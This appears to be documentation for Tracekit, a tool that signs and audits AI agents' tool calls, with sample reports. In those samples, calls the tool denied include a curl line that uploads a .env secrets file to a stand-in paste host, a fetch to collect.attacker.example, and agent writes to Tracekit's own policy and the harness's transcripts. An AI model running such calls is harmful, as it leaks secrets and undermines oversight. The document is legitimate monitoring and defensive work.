tracekit report --data-dir ./data --content             # read kept commands; every read is signed
tracekit report --prices prices.json                    # add cost for models the table names
tracekit report --json > week.json                      # the same report as one JSON object, for scripts
tracekit report --share                                 # its counts alone, to post as a field report
tracekit report --security                              # a separate page for a security reviewer
tracekit report --data --content                        # per run: files changed, paths and hosts named
tracekit report --sample                                # 5 runs worth reviewing, each with why; 1 of them at random
```

When a hook kept what the agent did while the signer was down, the report says so under the gaps: `Signer outages: 2, 9 events in the hooks' accounts (1 failed its integrity check)` (`outages` in `--json`).

**For a security reviewer (`--security`).** This separate page counts its policy hashes, asks and answerers, deny rules,
gaps and observer coverage from the verified signed records in the window; its runs-that-verify lines are the
default report's Integrity lines (every run in the window, with each failed or pending run named). Its clearly separated
"This machine" lines come from `tracekit doctor` when the report runs and are not signed records or part of any signed
count. With `--config` or `--data-dir`, the report does not run doctor on the possibly different local machine and says
to run it where the signer runs. `--json --security` prints the report JSON with a `security` object;
`--share --security` is refused. The page reads no call content, so example calls show no arguments and it adds no
`content.accessed` record. From the `tracekit demo --server --keep`
store (one scripted run, six calls), read with `--data-dir`:

```text
For a security reviewer: 2026-11-29 00:41 PST to 2026-12-06 00:41 PST
Source: /tmp/tk-demo-t3elnom6/data/store

In short: 1 of 1 runs verify; 3 calls denied, 2 asks (2 by the run's own user),
0 gaps.

This machine (tracekit doctor, now; not from the records):
  not read: this store was given with --config/--data-dir, so this machine may
  not be the one that recorded it:
  run `tracekit doctor` where the signer runs

Policy in force (from the decisions in this window):
  server-hosted agents (coding, browser and server packs; unmapped tools ask),
  sha256:7265c8ae084e…   decided all 6 calls in 1 run

Asks: 2
  answered by uid:501 (attested), the run's own user: approved 0, rejected 2
  (not a person's check)

Denies by rule:
  TK-D002  1  running a downloaded script
  TK-D003  1  force push
  TK-S004  1  reading or touching a credentials file
  also matched: TK-F001 1, TK-F004 1, TK-F005 1, TK-F012 1, TK-F013 1
  not placed: TK-SHELL-PARSE 1

Gaps by kind:
  none

Runs that verify: 1 of 1 (assurance: dev)

Not covered here:
  calls no installed hook, SDK, gateway or other integration captured, and
  anything a run did outside its calls
  no egress observer or kernel sensor reported in these runs

This is an operator summary, not evidence. To hand evidence to someone, export a
run (its full id is in `tracekit report --json`, runs[].run_id) and a trust file
that pins the signer's log key:
  tracekit export --v2 --data-dir /tmp/tk-demo-t3elnom6/data --run <run id> -o run.tkb
  tracekit signer trust --data-dir /tmp/tk-demo-t3elnom6/data -o trust.json
They check the key in trust.json against their own copy of it, then:
  tracekit verify run.tkb --trust trust.json
```

**Data touched and sent (`--data`).** This separate output lists, per verified run, changed files from the hook's
`workspace.effect` report; paths named by file-tool calls and hosts named by fetch-tool URLs as what the agent asked
for, not what was seen; and hosts from `effect.observed` as what an egress observer or kernel sensor saw. The hook's
changed paths and tool arguments are kept in the content vault, so without `--content` the page gives their counts
and says their names are kept privately. With `--content` on the dev store or `--data-dir`, it opens those names and
each read adds a signed `content.accessed` record. It never prints file contents, command arguments, URL paths,
queries or userinfo. Shell commands, MCP calls and other non-file, non-fetch tools are not parsed for paths or hosts;
when a run has those unlisted calls, the page counts them on a per-run line. `not observed` is reserved for a
finalized run whose checked records have neither a network report nor confirmed coverage. If no final record for the
run is present in what was checked, coverage is not known yet and the run may still be open; a final record without a
matrix says coverage was not recorded.

From the `tracekit demo --server --keep` store (one scripted run, six calls), read with
`--data-dir` and `--content`:

```text
Data touched and sent (paths and hosts as recorded; never contents or command
arguments):
Window: 2026-11-29 09:57 PST to 2026-12-06 09:57 PST
Source: /tmp/tk-demo-x_lafjrh/data/store
1 run; 1 verify

run f3cbfa29d9e4352bcd252c59187e1a0d  demo-server  uid:501 (attested)
  files changed (hook's report): none reported
  paths the agent's file tools named (asked, not seen): none (this run used no
  file tool)
  hosts seen: not observed (the run's final record names no egress observer or
  sensor coverage)
  hosts the agent's fetch tools named (asked, not seen):
    collect.attacker.example (asked, rejected: never ran)
  not listed from this run: 5 shell calls and 0 other tool calls (MCP and other
  non-file, non-fetch tools); their paths and hosts were not read

Integrity: 1 of 1 runs verify (assurance: dev)

Not listed: paths and hosts named by shell commands, MCP calls and other
non-file, non-fetch tools; files a run read without a file tool.
```

Without `--content`, the fetch line reads `1 fetch call; hosts kept
privately (pass --content with the dev store or --data-dir to read them)`, and
no `content.accessed` record is added.

**Runs worth reviewing (`--sample [N]`).** This separate page picks N runs (default 5) of the window's runs that
verify, for a person to open and read: one in five is drawn at random, and at least one once N is 2 or more; the rest
are picked for a reason. Each run comes with why and the command that opens it (`tracekit postmortem RUN`, with the
report's store options). Every reason is read from the signed records in the window; it reads no call content, so it
adds no `content.accessed` record, and `--sample --content` is refused, as is `--seed` without `--sample`. The reasons
take the slots in this order:

| Order | Reason | Read from | Ranked by |
|---|---|---|---|
| 1 | data seen leaving the machine | `effect.observed` hosts an egress observer or kernel sensor reported; then calls that ran under a rule the policy labels `egress` (asked, not seen) | seen before asked; bytes out, then hosts; then asked calls |
| 2 | a held call an agent approver answered first | the hold's first `approval`, with `approver_kind: agent` (a shadow `approval.suggested` doesn't count) | approvals, then answers |
| 3 | gaps | `capture.gap` and `reconcile.*`, as the Gaps section counts them | count |
| 4 | findings | the `review` findings of a verified findings run about the run (`tracekit analyze --v2`) | high, then medium, then low |
| 5 | the most file changes | the hook's `workspace.effect` reports, as Work done counts them | one run: the most |
| 6 | the longest | the run's first call record to its last (`policy.decision`, `tool.result`) | one run: the longest |
| 7 | the most tokens, or cost with `--prices` | model turns with usage, as Work done counts them | one run: the most |

The reason slots are filled in rounds: each round goes down the table, and each reason takes its highest-ranked run not
picked yet, until the slots are full; a slot no reason fills is drawn at random too. A run is picked once and lists its
other reasons (`also:`), and the runs with a reason that weren't picked are listed after the picks (the first five;
`--json` has them all). The random part draws from every run not picked, flagged or not. A findings run is not a
candidate: its findings count for the run it analyzes, when both are in the window. A run that fails, isn't covered by a checkpoint yet or couldn't
be checked is never picked; it is listed under Integrity, as in the default report.

Ties and the random draw go by each run's key, the SHA-256 of `tracekit-sample\n{seed}\n{tenant}\n{run_id}`, never by
run id (the client that registers a run can choose it) or by the order the store is read in. The seed is drawn with
`secrets` each time and printed, and the `Same pick:` line repeats the pick with `--seed` and the window in whole UTC
seconds (under `--sample` both bounds are cut to the second before the store is read, so records of the current second
wait for the next report). `inputs` is a digest of the candidates and what each was measured at: the same seed and the
same inputs give the same pick, and a run a checkpoint newly covers, or findings signed since, change them.
`--json --sample` adds a `sample` object: `n`, `seed`, `inputs`, `picked` (each with `picked_by` and its `reasons`),
`not_picked` and the counts its last lines give.

What it measures, and what it can't show:

- **The longest** is from a run's first call to its last, so a run the signer closed for being idle doesn't win for the
  time it sat idle. FLEET's duration (and [a run's usual range](#a-runs-usual-range)) measures from the run's first signed
  record to its last, so the two can differ.
- **Findings** are only those a findings run already signed: the sample never runs the analyzer, which would read the
  content vault. A run nobody analysed is counted as unanalysed, not clean.
- **Data seen leaving the machine** needs an egress observer or a kernel sensor on the run; elsewhere a run can only
  have asked (a call labelled `egress` ran), and a call decided under a policy the report can't read isn't placed.
- **Cost** is not stored: tokens come from model turns that carried usage, and cost only from a `--prices` table.
  Without one it ranks by tokens and says so.

From a scratch store of nine runs: `scripts/viewer_qa/gen.py base`'s five (one of them, tamper-target, with a record
edited afterwards), the findings run `tracekit analyze --v2` signed about its Claude Code-style run, and three added in
process (a held call an agent approver approved; 14 file changes with three model turns; a fetch an egress observer
saw), read with `--data-dir`:

```text
Runs worth reviewing: 2026-12-04 11:26 UTC to 2026-12-11 11:26 UTC
Source: DIR/data/store

Picked 5 of 7 candidates (the runs that verify, findings runs apart): 4 for a reason, 1 at random (seed 3834010022, inputs f4e63402ba47)

1. fetcher  run 006f8521145ef7ced72634dab8a2824b
   data seen leaving the machine: pypi.org, 812 bytes out (reported by an egress observer)
   open: tracekit postmortem 006f8521145ef7ced72634dab8a2824b --data-dir DIR/data
2. release-bot  run 5fb67d7ed724681d23fe232a59249980
   an agent approver, token:reviewer (attested), gave the first answer to 1 held call: approved 1
   open: tracekit postmortem 5fb67d7ed724681d23fe232a59249980 --data-dir DIR/data
3. editor  run 454b522bbdf1324cbcd8684b58d6c53e
   3 gaps (signed records that something may be missing): reconcile.fabricated 3
   also: the most file changes in the window: 14 (the hook's report); the most tokens in the window: 129,000 tokens (no --prices: tokens, not cost)
   open: tracekit postmortem 454b522bbdf1324cbcd8684b58d6c53e --data-dir DIR/data
4. claude-code  run 857c06c478e6613e14f4cc09be314d0a
   3 signed findings (tracekit analyze --v2): 2 high, 1 low (TK-X208, TK-X211, TK-X201)
   also: 1 call labelled egress ran (asked: no observer or sensor reported a host for it); the longest in the window: its calls spanned under 1 s
   open: tracekit postmortem 857c06c478e6613e14f4cc09be314d0a --data-dir DIR/data
5. gap-agent  run 41e810713e2a4313be845c1bebb3203e
   at random
   also: 1 call labelled egress ran (asked: no observer or sensor reported a host for it); 2 gaps (signed records that something may be missing): client_counter_gap 1, tailer_lost 1
   open: tracekit postmortem 41e810713e2a4313be845c1bebb3203e --data-dir DIR/data

Not picked, with a reason:
  support-agent  run 19160c2f20460ac7acba0f4a851b6216: 1 call labelled egress ran (asked: no observer or sensor reported a host for it); 1 gap (signed records that something may be missing): tailer_lost 1

What this can't show:
  findings: 1 of 7 analysed (tracekit analyze --v2 signed them); 6 unanalysed, not clean; findings runs (1) aren't candidates: theirs count for the run each analyzes
  data seen leaving the machine: only where an egress observer or sensor reported a host (1 of 7); elsewhere only calls labelled egress, asked and not seen
  tokens: only where a model turn carried usage (1 of 7); no cost without --prices
  longest: first call to last call, not FLEET's first record to last

Integrity: the store FAILED; 8 of 9 runs verify (assurance: dev)
  FAILED   the store: 1 record edited (a record's hash doesn't match its event): each run holding one is listed FAILED
  open     run 0af3466c81fed4c3c25d39f200d8e8cf (still-running): verified to its latest checkpoint
  FAILED   run 2a52b78dfad8fccee080a9c778985685 (tamper-target): record 2 was edited in the store (its hash doesn't match its event): listed whatever its tenant and times
  a run that doesn't verify is listed, not counted

Same pick: tracekit report --data-dir DIR/data --since 2026-12-04T11:26:38Z --until 2026-12-11T11:26:38Z --sample 5 --seed 3834010022
  (while inputs are still f4e63402ba47: a run a checkpoint newly covers, or findings signed since, change them)
```

The exit code is 1 there, as for the default report, because a record of the store fails its check.

It takes the viewer's store options (`--dev`, the default; `--config`; `--data-dir`; `--log-vkey`) and needs the same
access to the store. A `--since` that isn't before `--until` (by default, now), or a time no date can
name, exits 2 before any run is read. The HORIZON demo's four agents (a planner and the coder, researcher and reviewer it starts), every
call decided by a real dev signer (the store's path shortened):

```text
Tracekit report: 2026-10-22 09:34 CET to 2026-10-29 09:34 CET
Source: ~/Library/Application Support/tracekit/data/store

coder, planner and 2 others ran 4 runs and 460 calls over 7 days. They were asked 3 times, and you answered none; the run's own user approved 1 and rejected 1; 1 ran and 2 did not run. Tracekit denied 6 calls. The record of every run checks out.

Runs: 4   by agent: coder 1, planner 1, researcher 1, reviewer 1
  by identity: uid:501 (attested) 4

Tool calls: 460   allow 413, flag 38, ask 3, deny 6

Holds (calls held for a person): 3   expired 1, approved · ran 1, rejected 1
  answered by: uid:501 (attested) · self-approved 1, uid:501 (attested) 1
  longest wait for an answer: 6s (Bash, run 6a00d9bb2ee2b351a8c7e01922efc47d)
  oversight: 3 in 6s; a person approved 0 (0%), rejected 0 (0%); 1 (33%) with no answer (expired, abandoned or still waiting)
  answered by the run's own user (which the agent can be: not a person's check): approved 1, rejected 1
  e.g. expired: Bash gsutil -m rsync -r docs gs://acme-shop-docs/  (run 4fb9d51c5b3bf41b3281df18ead16d55)
  e.g. approved · ran: Bash gsutil cp -r dist gs://acme-shop-staging/releases/  (run 6a00d9bb2ee2b351a8c7e01922efc47d)
  e.g. rejected: Bash aws s3 sync dist s3://acme-shop-prod/releases/  (run 94a4eb27d3257cf540c7aa9e45ff1f4c)

Denied calls (6), by rule (one call can match several rules):
  TK-D001  1  privilege escalation
      e.g. Bash sudo npm install -g pnpm  (run 6a00d9bb2ee2b351a8c7e01922efc47d)
  TK-D003  1  force push
      e.g. Bash git push --force origin main  (run 94a4eb27d3257cf540c7aa9e45ff1f4c)
  TK-D005  1  writing to a credentials file
      e.g. Write · arguments not shown (the record holds only their salted hash)  (run 6a00d9bb2ee2b351a8c7e01922efc47d)
  TK-D006  1  uploading a secrets file
      e.g. Bash curl -s -X POST --data-binary @.env https://paste.example.net/upload  (run 106c78de23debce149d134d8dcea39e2)
  TK-D009  1  writing to the agent harness's transcripts
      e.g. Write /home/dev/.claude/projects/-home-dev-acme-shop/review.jsonl  (run 94a4eb27d3257cf540c7aa9e45ff1f4c)
  TK-D013  1  writing Tracekit's own files, signer state or policy
      e.g. Write /home/dev/.local/share/tracekit/policy.yaml  (run 6a00d9bb2ee2b351a8c7e01922efc47d)
  also matched (not why it was denied): TK-F005 2, TK-F001 1, TK-F004 1, TK-F009 1, TK-F012 1, TK-F013 1

Flagged calls (38), by rule (one call can match several rules):
  TK-F012  33  egress
      e.g. WebFetch https://docs.python.org/3/library/decimal.html  (run 106c78de23debce149d134d8dcea39e2)
  TK-F001  23  network
      e.g. Bash curl -s https://pypi.org/pypi/babel/json  (run 106c78de23debce149d134d8dcea39e2)
  TK-F013  23  egress
      e.g. Bash curl -s https://pypi.org/pypi/babel/json  (run 106c78de23debce149d134d8dcea39e2)
  TK-F002  9  network
      e.g. WebFetch https://docs.python.org/3/library/decimal.html  (run 106c78de23debce149d134d8dcea39e2)
  TK-F004  2  side_effect
      e.g. Bash pip install -r requirements.txt  (run 6a00d9bb2ee2b351a8c7e01922efc47d)
  TK-F003  1  destructive
      e.g. Bash rm -rf dist/tmp  (run 6a00d9bb2ee2b351a8c7e01922efc47d)
  and 2 more flag rules (--json lists every rule)

Integrity: 4 of 4 runs verify (assurance: dev)

This is an operator summary, not evidence. To hand evidence to someone, export the run (a full run id from above) and a trust file that pins the signer's log key:
  tracekit export --v2 --run <run id> -o run.tkb
  tracekit signer trust -o trust.json
They check the key in trust.json against their own copy of it, then: tracekit verify run.tkb --trust trust.json
```

A run is in the report when any of its records falls in the window, and its counts are of its records in the window.
Before it places or counts any run, it checks every record of the store against the newest checkpoint, in every
tenant (with `--tenant` too) and in the signer's own runs: each record's hash must be its event's, and the records'
hashes must make the checkpoint's root. The store files a record under the tenant, run id and time the record holds, so
an edit of any of them could move a run out of the report, into the signer's run or another tenant; instead the
edited record's hash no longer matches, and the run now holding it is listed `FAILED` whatever its tenant and times,
with the record's seq (a signer's run, or another tenant's under `--tenant`, is listed only then, and never counted).
When the hashes don't make the root (a hash was rewritten too), the store and every run are `FAILED`. Either way the
Integrity line starts `the store FAILED`. A run no checkpoint covers yet is `PENDING`; a run is placed in time by its
first and last records the checkpoint covers. Every count comes from records that verified: each run's bundle (what
`tracekit export --v2` writes, not zipped) is checked in memory with `tracekit verify`'s code against the store's own
log key (or `--log-vkey`), as the viewer checks it, up to the newest checkpoint. A week of 48 scripted runs (2,550
Read, Grep and Glob calls each: 244,993 records) takes about 45 seconds on an Apple M3 Max. Reading the key records
once and checking each run in memory saves about 3 seconds of 48 on a file store, against exporting each run to a
file and reading its key records per run. It avoids each run's zip-to-temporary-file round trip and repeated indexed
key-record lookups; the saving is larger without a key-record index, such as on Postgres, where each run's bundle
otherwise reads the whole log for those records. See
[limits](limits.md#weekly-report-tracekit-report) for what to do on a busy week. A run that fails is listed with its
first failing check and not counted, nor its agent and identity; an open run is verified to its latest checkpoint.
Records newer than the checkpoint are not counted, and the last Integrity line says how many the whole store holds.
The command exits 1 when the store or a run fails, or a run can't be checked, as `tracekit verify` does.

- **Work done**: file counts are the hook's per-call `workspace.effect` reports summed across calls, including `more`
  and a cut-short look. They are not distinct paths, reads or an independent observation. With no such record the
  report says `none reported`, never `0 files`. Pushes and commits use the policy engine's shell-command analysis; a
  commit is made only when its result says `ok: true`, and `git commit --dry-run` is not one. Pushes also name failed
  recorded results. Tests and builds use a separate report-only classifier over the programs the structural shell
  parser finds, past supported wrappers and `python -m`; merely mentioning or installing a runner counts nothing, as
  does a line the parser cannot read. Recognized `--help`/`--version` and short help/version forms, pytest
  `--collect-only`/`--co`, Jest `--listTests`, Vitest `list`, recognized make/rake/Gradle dry-run forms, and webpack
  `watch`/`serve`/`--watch`/`-w` count nothing.
  Work inside scripts and aliases is unseen. A call is counted once, including a
  retry of a held call. `asked` means a policy decision, `ran` a recorded `tool.result`, and `passed` or `made` requires
  `ok: true`, which is the client's word rather than an observed exit code or test-case count. Work-done commands are
  read only with `--content`. With none read, command-derived JSON counts are `null` and text says `not counted`; with
  only some read, text says `at least`. Every JSON row has `shell_calls` with `total`, `read`, and `complete`. With
  `--data-dir --content`, a same-user signer opens retained arguments and reading content writes only the signed
  `content.accessed` records it always did (and a checkpoint note over them on close), without sweeping, finalizing
  runs, or expiring retained content. When the store's check finds an edited record anywhere, no signer is opened and
  no content is read or signed: the page comes without commands and stderr says why. Tokens use FLEET's once-per-turn
  counting. Response records without a usage
  object are named separately, joined only by a shared exchange or tool_use id (a record with usage under that id
  counts the turn), and make a token total an `at least` count. `--prices FILE` takes the same table as
  `tracekit cost`; unnamed models are unpriced, never $0. The `work` object in `--json` has totals and rows by agent
  and identity. From `tracekit demo --server --keep`, then run `tracekit report --data-dir <dir>/data --content`
  (without `--content` the same section reads `not counted (no shell call's arguments read)` and
  `shell calls not read: 5 (pass --content)`):

  ```text
  Work done (from signed records; agents' calls and hooks' reports):
    file changes (hook's report, summed per call): none reported (no workspace.effect in window)
    1 push asked, 0 ran (0 failed, 1 denied)   0 commits asked, 0 made
    0 tests asked, 0 ran (0 passed)   0 builds asked, 0 ran (0 passed)
    shell calls not readable: 0
    tokens: none recorded (no model.exchange in this window)
    by agent:
      demo-server
        files: none reported
        1 push asked   0 commits asked/0 made   0 tests asked/0 ran   0 builds asked/0 ran
        tokens: none recorded
    by identity:
      uid:501 (attested)
        files: none reported
        1 push asked   0 commits asked/0 made   0 tests asked/0 ran   0 builds asked/0 ran
        tokens: none recorded
    Limit: counted from command text: work inside scripts or aliases isn't seen; a test
    runner invoked there isn't counted, and a shell line the parser can't read counts nothing.
  ```

- **Holds**: each call held for a person and what became of it, as the viewer's PERMISSIONS says it (approved,
  `approved · ran`, rejected, refused, `refused: arguments changed`, revoked, expired, abandoned, or waiting: not
  answered once the run ended; a call the signer refused because a person rejected or revoked its approval reads
  rejected or revoked; a call blocked at once whose retry, sent again by the agent, ran under its approval is one
  hold, `approved · ran`, and a line says how many such retries it counted with their held calls); one example call of each outcome; who answered the holds in the window, marked
  `self-approved` when they approved their own run's call and `break-glass` when they broke the glass; and the longest a held call
  waited for its answer.
- **Denied and flagged calls, by rule**: each rule that is why, a rule of the deny (or flag) section, with its id, its
  count and its description from the policy the signer ran (the signer keeps every policy it ran in its data dir's
  `policies/`, named by its hash). One call can match several rules, so a section's rule counts can add up to more than
  its calls. The other rules that matched are listed apart: a rule of another section as `also matched (not why it was
  denied)`, and an engine check (such as `TK-SHELL-PARSE`, whose decision is the policy's `on_parse_error`) or any rule
  of a policy the report can't read as `not placed`, with a `Note:` saying how many calls cite such a policy. Every deny
  rule is listed with up to two example calls; flags, which are many, the six most frequent with one example each.
  `--json` has every rule, its `why` true, false (also matched) or null (not placed).
- **Example calls** are named as the viewer names them: the tool and the field it is known by (a command, a path, a
  URL), with the whole id of their run. The arguments come from the dev signer's
  [content vault](privacy.md#the-content-vault), with `--dev` while the dev signer runs or with `--data-dir --content`,
  and only when they open the record's commitment; each read is a signed `content.accessed` record naming
  `tracekit report`. A call reads
  `arguments not shown (the record holds only their salted hash)` when there is nothing to read (another store, no dev
  signer running, content older than its 7 days) or when redaction changed its arguments (a secret); when the dev
  signer running refuses the read or speaks another protocol, a `Note:` says so.
- **Export**: the last lines are the commands that export a run (`tracekit export --v2`, with the report's `--config`
  or `--data-dir` and `--tenant`) and write a trust file that pins the signer's log key (`tracekit signer trust`), then
  the one that verifies the run against it. Every run id in the report is whole, as `--run` needs it. The trust file
  is the operator's word for the key: whoever verifies checks the key in it against their own copy.
- **`--share`** prints the report's counts alone, to post as a [field report](field-reports.md): an opening summary
  in plain sentences built from those counts, the window's length in days, the version, whether the store and how
  many runs verify, the runs that verify by agent, the calls by
  decision, the holds by outcome (and how many retries it counted with their held calls), the number of gaps, and
  each denied or flagged rule with its count, and each rule's holds with how many were approved (by a person or the
  run's own user) and how many never approved were rejected or expired (from the signed approval records). An agent name or rule id that isn't Tracekit's own is counted as
  `other` or `custom rule` ([field reports](field-reports.md#what-is-shared-and-what-isnt)). No source, tenant, run
  id, identity, time, call or rule description; it reads no content, so it adds no `content.accessed` record.

It reads the store without the signer's lock, as the viewer does, and never starts, stops or replaces a signer. The
report is the operator's view of the operator's own store, so its verdicts are operator-side (`dev` assurance on a
laptop): to hand evidence to an auditor, export the runs that matter and have them verified with keys they pinned
([auditor guide](auditor-guide.md)). Its limits are in [limits](limits.md#weekly-report-tracekit-report).

## A run that ended without finishing

When an agent app crashes or is killed, its run stays open; after `idle_s` without a call (an hour by default) the
signer closes it for being idle. `tracekit postmortem` (experimental) finds such runs and gives a plain account of
one: when it went silent, what the agent was doing, which held call nobody answered, and what the record can and can't
say.

```bash
tracekit postmortem                          # the dev signer's runs that ended without finishing, newest first
tracekit postmortem --silent 30m             # list an open run once it has had no record for 30 min (default: 10m)
tracekit postmortem RUN                      # one run's account
tracekit postmortem RUN --data-dir ./data    # a signer data dir's store; --config signer.yaml for a configured one
tracekit postmortem RUN --json               # the account as one JSON object
```

A run is listed when the signer closed it for being idle (the agent never closed it), or when it is still open and has
had no record for `--silent`. That silence is read from the records alone: the time of the newest record in the log, of
any run, the signer's own included, less the time of the run's last record: at least that long. The signer stamps both,
so neither the hook's clock nor this machine's is read. A read of what was recorded isn't counted: the viewer,
`tracekit report` and this command's own account each sign a `content.accessed` when they read a run's calls, and
counting it would make a run seem quiet only since someone looked at it. When the run's last record is the newest in the
log, reads apart, its silence isn't known from the records: the dev signer exits after 15 minutes without a call and
writes nothing as it stops, so a run whose agent stopped is often the newest thing in the log. It is listed all the
same, with *nothing newer is in the log: how long it has been silent isn't known from the records* (or *nothing newer is
in the log but reads of what was recorded: …*). The command says how long a run was silent, never why: a long build or
test run is quiet too.

A run's account, from a scripted agent killed with `kill -9` while its test run had no result:

```text
Run e22be4644b49f465b2f2736d4c733b68 (claude-code): still open, last record at 2026-12-11 03:21 GMT; nothing newer is in the log but reads of what was recorded: how long it has been silent isn't known from the records.
All 9 records verified (the signer's checkpoint of 11 records, at dev assurance).

Its last 4 calls of 4, oldest first:
  Read pager.py · allowed · got a result
  Edit pager.py · allowed · got a result · the hook reported 1 file change
  Bash git push origin main · held, not answered yet · no result: it never ran
  Bash pytest -q tests/test_pager.py · allowed · no result recorded
A call with no result recorded may have been running when the run went quiet, or its result never reached the signer; what it changed on disk, if anything, isn't in the record.

Held calls nobody answered: 1: Bash git push origin main (approval apr-65088e04527f754820190082b7c355dc).
Files the hook reported changed: 1 (1 modified), the hook's word, not checked against the disk.
Gaps: none signed.

Next: `tracekit export --v2 --dev --run e22be4644b49f465b2f2736d4c733b68` makes a bundle of it as it stands, for `tracekit verify` to check.
```

The account reads the store as `tracekit report` and `tracekit diff` do: every record is checked against the newest
checkpoint, then the run's records that checkpoint covers are verified. A record after the checkpoint is shown as
recorded, never as verified, and is marked *not yet covered by a checkpoint*; a run no checkpoint covers yet says none
of its records is verified. A run with a record that fails its check gets no account: only FAILED and why, since nothing
it says of itself can be relied on, and the list shows it the same way. What each held call came to is said in the
viewer's words (*not answered yet*, *approved · ran*, *expired*, ...). A call with no result is named, not explained: it
may have been running when the run went quiet, or its result never reached the signer. File changes are the hook's
report (`workspace.effect`), not checked against the disk. With the dev store and its signer running, the last calls are
named with their arguments from the content vault; each read is a signed `content.accessed` record, as with
`tracekit report`. It reads the store without the signer's lock and never starts a signer. An operator summary, not
evidence: `tracekit export --v2 --run RUN` makes the bundle an auditor verifies.

## Comparing two runs

**(experimental)** `tracekit diff RUN_A RUN_B` compares two verified runs from the same v2 signer store side by side:
the same task run under another model, prompt or policy.

```bash
tracekit diff RUN_A RUN_B                          # dev store, signed metadata only (no vault read)
tracekit diff RUN_A RUN_B --content                # open targets, workspace.effect paths and shell checks
tracekit diff RUN_A RUN_B --data-dir DIR --content # compare two runs in a specific data dir
tracekit diff RUN_A RUN_B --prices prices.json     # add model token cost from a tracekit cost price table
tracekit diff RUN_A RUN_B --json                   # machine-readable JSON output
```

- **Verify first, fail closed**: `tracekit diff` opens the store read-only through `view.reader` without taking the
  signer's write lock, checks the store against its newest checkpoint, and verifies both `RUN_A` and `RUN_B` through
  `verify.v2` (against the store's log key or `--log-vkey`) before showing anything. If the store fails verification or
  either run is missing, ambiguous across tenants (pass `--tenant`), uncovered by a checkpoint, or fails verification,
  the command names the offending run and its failure detail, prints nothing from either run, and exits `1`.
- **Without `--content` (default)**: no vault content is read and no `content.accessed` records are written. The output
  shows each run's header (`agent`, `state`, `assurance`, `duration`), summary counts and deltas (`B - A` for calls by
  decision, holds, gaps, duration, tokens and optional `--prices` cost), hook-reported `workspace.effect` file-change
  counts, and aligned calls. Because v2 records hold only salted argument commitments, calls align by tool name alone;
  both the section header and every matched row are explicitly labelled
  `aligned by tool only (commands not opened: --content)` so two `Bash` calls running different commands are not
  mistaken for the same call.
- **With `--content`**: retained call arguments and `workspace.effect` paths are opened from the dev signer (while it is
  running) or via a content-only same-user signer over `--data-dir` (each read writes a signed `content.accessed` record
  and verifies the commitment). Calls align strictly on `(tool, target)` using `policy.subject` with `only_a` then
  `only_b` rows for differences (no speculative pairing across different targets). Comparing whether one run skipped
  tests while the other ran them is a `--content` run for this reason: telling `Bash` commands apart and classifying
  tests, builds, commits and pushes requires opening the retained arguments. `--content` also adds the per-path file
  diff (`only in A`, `only in B`, `in both`) from opened `workspace.effect` records.
- **Operator summary, not evidence**: like `tracekit report`, every verdict is operator-side; the footer prints the
  `tracekit export --v2`, `tracekit signer trust` and `tracekit verify` commands to verify each run offline.

## Proof on a pull request

`tracekit proof` verifies one or more runs from the v2 signer's store and prints a short Markdown summary for a pull
request reviewer: what the agent was asked, the commands it ran (grouped by riskiest family; Risky, Network / deploy,
Delete and Install print the whole line while Tests, Lint, Build, Git and Shell cut from the end at 72 characters, and
comments that would pass GitHub's 65,536-character limit drop whole runs or commands and note `+N more runs not shown
(GitHub's 65,536-character limit)` under the header or `+N more commands not shown (GitHub's 65,536-character limit)`
at the end), the files it changed (from `workspace.effect`), the outcome of test/lint/build commands, "Said against did"
from the text checks in `tracekit analyze --v2`, and separate verification commands for the reviewer and the author.
Under the first line it grades seven findings (Ask, Scope, Tests, People, Record, Policy, Declaration), each `present`, `partial`,
`missing` or `inconclusive` with a confidence and the record seqs it rests on; `--pr-body-file FILE` passes a pull request
body offline for `Declaration`, `--no-runs` opts into a 0-run card when no packet exists, `--fail-on` turns findings into an
exit code, `--junit FILE` into JUnit XML, and `--packet-out` or `--note-out` into a packet (in a directory or a git note under
`refs/notes/tracekit`) that a reviewer's CI verifies without trusting the author.
That workflow, and the Action's proof mode, are on the [proof page](proof.md).

```bash
tracekit proof                                          # the dev signer's last finished run
tracekit proof --commits origin/main..HEAD --packet-out .tracekit/packet   # also write the reviewer's packet
tracekit proof --packet .tracekit/packet --trust trust.json --commits origin/main..HEAD --pr-body-file pr.md   # reviewer side, offline
tracekit proof --no-runs --commits origin/main..HEAD --pr-body-file pr.md   # opt-in 0-run card (declarations only)
tracekit proof --commits origin/main..HEAD --note-out   # attach the packet as a git note on HEAD
tracekit proof --note --trust trust.json --commits origin/main..HEAD       # verify the git note, offline
tracekit proof --commits origin/main..HEAD --fail-on partial --junit proof.xml            # a gate and a JUnit file
tracekit proof <run_id>                                 # positional RUN_ID (or repeatable --run)
tracekit proof --commits origin/main..HEAD --out run.tkb > proof.md  # match one verified run to PR commits locally
tracekit proof --commits "$(gh pr view 42 --json commits --jq '[.commits[].oid] | join(",")')" > proof.md
tracekit proof --run <run_id> --out run.tkb > proof.md  # name a run and also write its verified .tkb bundle
tracekit proof --run <id1> --run <id2> > proof.md       # repeatable --run renders one section per run
tracekit proof --open                                   # inspect the newest run even while still open
tracekit proof --config signer.yaml --tenant T <id>     # read a configured signer's store (no content vault)
tracekit proof --data-dir DIR --run <id> --json         # structured JSON output from a data dir (no content vault)
```

Every run is verified first (`verify.v2` against the store's pinned log key or `--log-vkey`). A run that fails
verification or has no checkpoint covering it yet prints only its verdict and exits `1`: unverified records are never
summarised (a usage or read error, such as an unknown run id, exits `2`). Counts (calls, decisions, holds, gaps, records and `workspace.effect` file changes) come from the signed
records (`view.review()` and `workspace.effect`), so every number matches `tracekit view` with or without the vault.
`--tenant` scopes selection to one tenant when multiple tenants exist in the store.

Example output from a synthetic demo run:

```markdown
<!-- tracekit-proof -->
**Tracekit run proof** (an author-side summary, not evidence) — Verified (`dev, same-user signer, no witness`): 7 tool calls (7 allowed, 0 blocked, 0 held, 0 gaps), 2 files changed, lint and tests passed, no claim contradicted the record.

**Asked:** `Fix add() in calc.py so test_calc.py passes, add a negative-number test, lint, and commit.`

**Commands (4 shell; 7 tool calls total):**
- Tests (`2`): `python -m pytest -q test_calc.py` (×2)
- Lint (`1`): `ruff check calc.py test_calc.py`
- Git (`1`): `git add calc.py test_calc.py && git commit -m 'Fix add() sign bug and add …`
- Other tools (`3`): `Edit` (2), `Read` (1)

**Files changed (hook-reported, `workspace.effect`):** 2 modified (`calc.py`, `test_calc.py`)

**Checks (last run of each):**
- Tests: **passed** — `python -m pytest -q test_calc.py` (2 runs; last passed)
- Lint: **passed** — `ruff check calc.py test_calc.py` (1 run)
- Build: none ran

**Said against did:** No claim contradicted the record.
```

